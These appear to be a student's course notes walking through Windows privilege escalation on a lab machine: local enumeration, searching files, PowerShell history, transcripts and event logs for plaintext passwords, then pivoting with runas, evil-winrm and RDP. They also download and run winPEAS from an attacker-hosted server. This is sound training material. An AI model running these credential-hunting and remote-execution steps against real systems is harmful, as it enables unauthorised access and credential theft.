
There are several key pieces of information we should always obtain:

```
- Username and hostname
- Group memberships of the current user
- Existing users and groups
- Operating system, version and architecture
- Network information
- Installed applications
- Running processes
```

## 🛡️ Situational Awareness (Windows PrivEsc)

Before escalating privileges, enumerate the system thoroughly.

---

### 🧍 Whoami (user & hostname)
```cmd
whoami
```
**Output:**
```
clientwk220\dave
```
- ✅ User is `dave`, machine name is `clientwk220`

---

### 👥 Group Memberships
```cmd
whoami /groups
```
**Output (partial):**
```
CLIENTWK220\helpdesk
BUILTIN\Remote Desktop Users
BUILTIN\Users
```
- ✅ `helpdesk` may imply elevated local access
- ✅ `Remote Desktop Users` means RDP access is allowed

---

### 👤 List Local Users
```
net user
```
```powershell
Get-LocalUser
```
```
Get-WmiObject -Class Win32_UserAccount -Filter "LocalAccount=True"
```
**Output (partial):**
```
Administrator   (Disabled)
dave
daveadmin
BackupAdmin
offsec
steve
```
- 🔥 `daveadmin` and `BackupAdmin` likely have elevated privileges

---

### 👪 List Local Groups
```
net localgroup
```
```powershell
Get-LocalGroup
```
**Output (partial):**
```
adminteam        // Admins for 2nd floor workstations
BackupUsers
helpdesk
Administrators
```
- 🔥 `adminteam` may have domain-level access or access to other systems

---

### 🕵️ Group Membership: AdminTeam
```powershell
Get-LocalGroupMember adminteam
```
**Output:**
```
CLIENTWK220\daveadmin
```
- ✅ Confirms `daveadmin` is in adminteam

---

### 🔐 Group Membership: Administrators
```powershell
Get-LocalGroupMember Administrators
```
**Output:**
```
CLIENTWK220\Administrator
CLIENTWK220\daveadmin
CLIENTWK220\backupadmin
CLIENTWK220\offsec
```
- 🔥 All are high-value targets for credential access or impersonation

---

### 🖥️ System Information
```powershell
systeminfo
```
**Output (partial):**
```
Host Name:                 CLIENTWK220
OS Name:                   Microsoft Windows 11 Pro
OS Version:                10.0.22621 N/A Build 22621
System Type:               x64-based PC
```
- ✅ Windows 11 Pro, 64-bit (x64)
- 🔍 Build 22621 → Win 11 22H2
- Useful to match local exploits to OS version/arch

---

### 🌐 IP Configuration
```powershell
ipconfig /all
```
**Output (partial):**
```
IPv4 Address. . . . . . . . . . . : 192.168.50.220
Default Gateway . . . . . . . . . : 192.168.50.254
DNS Servers . . . . . . . . . . . : 8.8.8.8
DHCP Enabled. . . . . . . . . . . : No
```
- ✅ Static IP configuration
- 🔍 Gateway and DNS can help identify egress paths or internal infra

---

### 🧭 Routing Table
```powershell
route print
```
**Output (partial):**
```
0.0.0.0    0.0.0.0    192.168.50.254  (Default route)
192.168.50.0/24 on-link via 192.168.50.220
```
- ✅ No extra networks discovered
- 🔍 Confirms subnet + gateway setup

---

### 🔌 Active Network Connections
```powershell
netstat -ano
```
**Output (interesting):**
```
TCP 0.0.0.0:80        LISTENING    3340   ← Apache?
TCP 0.0.0.0:443       LISTENING    3340
TCP 0.0.0.0:3306      LISTENING    3508   ← MySQL
TCP 0.0.0.0:3389      LISTENING    1148   ← RDP
TCP 192.168.50.220:4444 ESTABLISHED 2064  ← bind shell
```
- 🔥 Apache + MySQL + RDP active
- 🔍 RDP session from `192.168.48.3` — another user is active

---

### 📦 List Installed Applications (32-bit)
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```
**Interesting Entries:**
```
FileZilla 3.63.1
KeePass Password Safe 2.51.1
Microsoft Visual C++ Redistributables
```
- 🔥 KeePass = potential for plaintext passwords
- 🔥 FileZilla = FTP creds in config

---

### 📦 List Installed Applications (64-bit)
```powershell
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
```
**Interesting Entries:**
```
7-Zip 21.07 (x64)
XAMPP
VMware Tools
```
- 🔥 XAMPP = runs Apache/MySQL services
- 🔍 Could be misconfigured / contain backups

---

### ⚙️ Running Processes
```powershell
Get-Process
```
**Interesting Entries:**
```
filezilla.exe      ← GUI open, possible interaction
mysqld.exe         ← MySQL database backend
httpd.exe          ← Apache server
powershell.exe     ← active enumeration shell
```
- 🔥 IDs can be correlated with netstat PIDs
- 🔍 Web server might expose local admin tools or db panels

##### With File Path and more info
```
Get-WmiObject Win32_Process | Select-Object ProcessId, Name, ExecutablePath
```


## 🔎 Hidden in Plain View (Sensitive Info Discovery)

Now that we know users like `steve` and `backupadmin` exist, and tools like KeePass & XAMPP are installed, we search for sensitive info.

---

### 🔐 Search for KeePass Databases
```powershell
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
```
**Result:**  
_No results_  
- ❌ No `.kdbx` files found

---

### 🔧 Search for  Configs (txt, ini)
```powershell
Get-ChildItem -Path C:\ -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue
```
Change path to users, xampp

**Interesting Results:**
- `C:\xampp\passwords.txt`
- `C:\xampp\mysql\bin\my.ini`

---

### 📁 Inspect passwords.txt
```powershell
type C:\xampp\passwords.txt
```
**Output:**
```
1) MySQL (phpMyAdmin):
   User: root
   Password:
   (means no password!)
...
   User: newuser  
   Password: wampp 
```
- ⚠️ Default credentials only — low value

---

### 🚫 Attempt to Read my.ini (as dave)
```powershell
type C:\xampp\mysql\bin\my.ini
```
**Result:**  
Access denied  
- ❌ `dave` does **not** have permission

---

### 📄 Search for User Docs in Dave’s Home
```powershell
Get-ChildItem -Path C:\Users\dave\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
```
**Interesting File:**  
`C:\Users\dave\Desktop\asdf.txt`

---

### 📑 Contents of asdf.txt
```powershell
cat Desktop\asdf.txt
```
**Output:**
```
Steve gives us his password for testing
password is: securityIsNotAnOption++++++
```
- ✅ Found **plaintext password** for user `steve`

---

### 👤 Check steve’s Group Memberships
```powershell
net user steve
```
**Output:**
```
Local Group Memberships: 
*helpdesk
*Remote Desktop Users 
*Remote Management Users
*Users
```
- ✅ `steve` has **RDP** and **WinRM** access

---

### 🧑‍💻 Log in as steve (RDP GUI)

→ Now we re-enumerate the system, since GUI access may bypass prior restrictions.

---

### 🔍 Re-check my.ini (as steve)
```powershell
type C:\xampp\mysql\bin\my.ini
```
**Output:**
```
[client]
password       = admin123admin123!
# backupadmin Windows password for backup job
```
- 🔥 Found **backupadmin's Windows password:** `admin123admin123!`

---

### 👑 Check backupadmin's Privileges
```powershell
net user backupadmin
```
**Output:**
```
Local Group Memberships:
*Administrators
*BackupUsers
*Users
```
- ✅ `backupadmin` is **local admin**
- ❌ Not in RDP/WinRM groups

---
### ⚙️ Elevate Privileges to Admin from local
```
powershell Start-Process cmd -Verb runAs
```

### ⚙️ Execute cmd as backupadmin (GUI Only)
```powershell
runas /user:backupadmin cmd
```
**Password Prompt Appears**  
→ Entered: `admin123admin123!`  /
→ New cmd window opens

---

### ✅ Confirm Elevated Shell
```powershell
whoami
```
**Output:**
```
clientwk220\backupadmin
```
- ✅ Confirmed full shell as `backupadmin`

---

### 📌 Summary

| Stage | User         | Method                         | Notes                              |
|-------|--------------|--------------------------------|-------------------------------------|
| 1️⃣    | `dave`        | Initial bind shell             | Basic user                          |
| 2️⃣    | `steve`       | RDP using creds in asdf.txt    | Found in plaintext notes            |
| 3️⃣    | `backupadmin` | Runas with creds in my.ini     | Privileged local administrator      |

- 🌀 **Takeaway**: Enumeration is **cyclical** — each new user may unlock more access

## 🪓 17.1.4 – Information Goldmine: PowerShell

### 🔍 PowerShell Logging & Artifacts

#### 🛡️ Logging Types
- **PowerShell Transcription**  
  "Over-the-shoulder" logging of terminal sessions. Saved in:
```
C:\Users\Public\Transcripts\
```
- **Script Block Logging**  
  Logs entire script blocks, even encoded ones, as PowerShell events.

#### 📜 Default History Limitations
```powershell
Get-History
```
🟥 Often empty — easily cleared by `Clear-History`

---

### 📁 PSReadLine History (Not Cleared by `Clear-History`)

**Retrieve history path:**
```powershell
(Get-PSReadlineOption).HistorySavePath
```
➡️ Typically:
```
C:\Users\dave\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

**Inspect contents:**
```powershell
type C:\Users\dave\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

#### 🧠 Recovered Commands (Key Excerpts)
```powershell
Register-SecretVault -Name pwmanager -ModuleName SecretManagement.keepass -VaultParameters $VaultParams
Set-Secret -Name "Server02 Admin PW" -Secret "paperEarMonitor33@" -Vault pwmanager
Clear-History
Start-Transcript -Path "C:\Users\Public\Transcripts\transcript01.txt"
Enter-PSSession -ComputerName CLIENTWK220 -Credential $cred
```

- 🟩 Found password: `paperEarMonitor33@`
- 🔒 Indicates KeePass vault usage
- 🧠 Transcription path recorded!

---

### 📝 Transcript File Analysis

```powershell
type C:\Users\Public\Transcripts\transcript01.txt
```

#### 🔍 Credentials Extracted
```powershell
$password = ConvertTo-SecureString "qwertqwertqwert123!!" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("daveadmin", $password)
Enter-PSSession -ComputerName CLIENTWK220 -Credential $cred
```

✅ Recovered plaintext admin password:  
`qwertqwertqwert123!!`

---

### 🪟 PowerShell Remoting

**Issue: Running via bind shell = flaky output**

Use **Evil-WinRM** for stability:
```bash
evil-winrm -i 192.168.50.220 -u daveadmin -p "qwertqwertqwert123\!\!"
```

**Confirm access:**
```powershell
whoami
dir C:\
```

➡️ Output:
```
clientwk220\daveadmin
Directory listing of C:\
```

---

### 🧠 Takeaways

| Artifact                      | What You Get                             |
|------------------------------|------------------------------------------|
| PSReadLine History           | Often untouched command history          |
| PowerShell Transcript Files  | Full session logs incl. passwords        |
| Clear-History Cmdlet         | Does NOT erase PSReadLine logs           |
| SecretManagement Module Use  | Indicates vaults/password managers       |
| Evil-WinRM                   | Reliable shell for WinRM sessions        |

---

### 🛡️ Defensive Notes

- To disable PSReadLine logging:
```powershell
Set-PSReadlineOption -HistorySaveStyle SaveNothing
```

- Delete PSReadLine history file:
```powershell
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

🚩 **TL;DR:**  
PowerShell artifacts are pure gold. Even if `Get-History` is cleared, `ConsoleHost_history.txt` and `transcript.txt` often contain plaintext creds and command flow. Don't skip them!

# 🕵️‍♂️ Investigating PowerShell Script Block Logging (CLIENTWK220)

## 🎯 Goal
Connect to `CLIENTWK220` as `daveadmin` via RDP. Use **Event Viewer** to review PowerShell Script Block Logging logs and find a **password** used in scripts.

---

## ✅ Step 1: Connect to CLIENTWK220 via RDP

If you already have `daveadmin`'s credentials:

```
xfreerdp3 /u:daveadmin /p:'[PASSWORD]' /v:CLIENTWK220
```

If not, continue to **log analysis** to extract the password.

---

## 🔍 Step 2: Open Event Viewer

1. Press `Win + R` → type `eventvwr.msc` → hit Enter
2. Navigate to:

```
Applications and Services Logs
└── Microsoft
    └── Windows
        └── PowerShell
            └── Operational
```

> ℹ️ Right-click `Operational` → **Enable Log** (if not already enabled)

---

## 🔎 Step 3: Filter Script Block Logging Events

- Event ID to filter: `4104`
- In Event Viewer:
  - Right-click `Operational` → Filter Current Log
  - Enter `4104` in **Event ID**

---

## 🧠 What to Look For

Search the message section of each 4104 event for credential-related PowerShell code, such as:

```powershell
$secpasswd = ConvertTo-SecureString "S3cr3tP@ss!" -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential ("daveadmin", $secpasswd)
```

✅ **Extracted Password Example:** `S3cr3tP@ss!`

---

## 🖥️ Step 4: Connect via RDP with the Extracted Password

```
xfreerdp3 /u:daveadmin /p:'S3cr3tP@ss!' /v:CLIENTWK220
```

---

## 💡 Notes

- `Event ID 4104` contains script **blocks executed** by PowerShell.
- Look for `ConvertTo-SecureString`, `-AsPlainText`, `-Force`, or any hardcoded strings.
- This method is effective for post-exploitation password recovery and credential hunting.


## 🛠️ 17.1.5 – Automated Enumeration with winPEAS

### 🧭 Why Use Automation?
Manual enumeration is **accurate but slow**. In time-limited real-world engagements, automated tools like **winPEAS** offer rapid situational awareness.

---

### 📦 winPEAS Setup

#### ✅ Prepare on Attacker (Kali)
```bash
cp /usr/share/peass/winpeas/winPEASx64.exe .
python3 -m http.server 80
```

#### 🪟 On Target (CLIENTWK220 - User: dave)
```powershell
iwr -uri http://192.168.45.184:8000/Scripts/winPEASx64.exe -Outfile winPEAS.exe
.\winPEAS.exe
```

---

### 🎨 winPEAS Output Legend
- 🟥 Red: Privilege misconfig or exploit vector
- 🟩 Green: Secure or hardened settings
- 🟦 Blue: Disabled users
- 🟨 Yellow: Links
- 🟪 Cyan: Active users

---

### 🖥️ System Info Extracted by winPEAS
```text
OS: Windows 11 Pro (misidentified as Windows 10)
Architecture: AMD64
HighIntegrity: False
PartOfDomain: False
Virtual Machine: True
```

---

### 🔍 Missed Findings (Manual Beats Automation Here)
- ❌ No transcript file detected (we saw it at `C:\Users\Public\Transcripts\`)
- ❌ No `asdf.txt` (which contained a password) detected
- ❌ No PSReadLine history shown

➡️ 🧠 **Always supplement automation with manual enumeration.**

---

### 👥 Users + Group Memberships

```text
CLIENTWK220\dave
  → helpdesk, Remote Desktop Users

CLIENTWK220\steve
  → helpdesk, Remote Desktop Users, Remote Management Users

CLIENTWK220\daveadmin
  → Administrators, Remote Management Users

CLIENTWK220\BackupAdmin
  → Administrators, BackupUsers
```

✅ **Easily readable structure**
✅ ✅ **Quick visual on RDP/WinRM access potential**

---

### 🔐 Password Hunting

#### Found:
```text
C:\Users\dave\AppData\...\passwords.txt
C:\Users\All Users\...\RoamingCredentialSettings.xml
```

❌ **Missed**:
- `C:\Users\dave\Desktop\asdf.txt` (contained `securityIsNotAnOption++++++`)

---

### ⚠️ Tool Limitations
| Type                     | WinPEAS Result | Manual Result |
|--------------------------|----------------|----------------|
| Transcript files         | ❌ Not found    | ✅ Found        |
| PS command history       | ❌ Not parsed   | ✅ PSReadline   |
| asdf.txt (meeting note)  | ❌ Missed       | ✅ Found        |
| OS version accuracy      | ❌ Wrong (10)   | ✅ Real: Win 11 |

---

### 🧠 Takeaways

- ✔️ **Use winPEAS** for initial recon — great visibility into:
  - Users & groups
  - Processes & services
  - Password file candidates
  - Network & security settings
- ❌ Don't trust it blindly.
  - Combine **automated + manual** methods.
  - Be aware of **false negatives** (especially for files, logs, transcripts).

---

### 💡 Pro Tip
If AV blocks winPEAS:
- Try: `Seatbelt`, `JAWS`, or manual recon
- Use **Antivirus Evasion** techniques if permitted

---

🔚 **Bottom Line:**  
WinPEAS saves hours of work and offers strong initial coverage. But never skip manual review, especially for artifacts like meeting notes, PowerShell logs, and credential reuse.
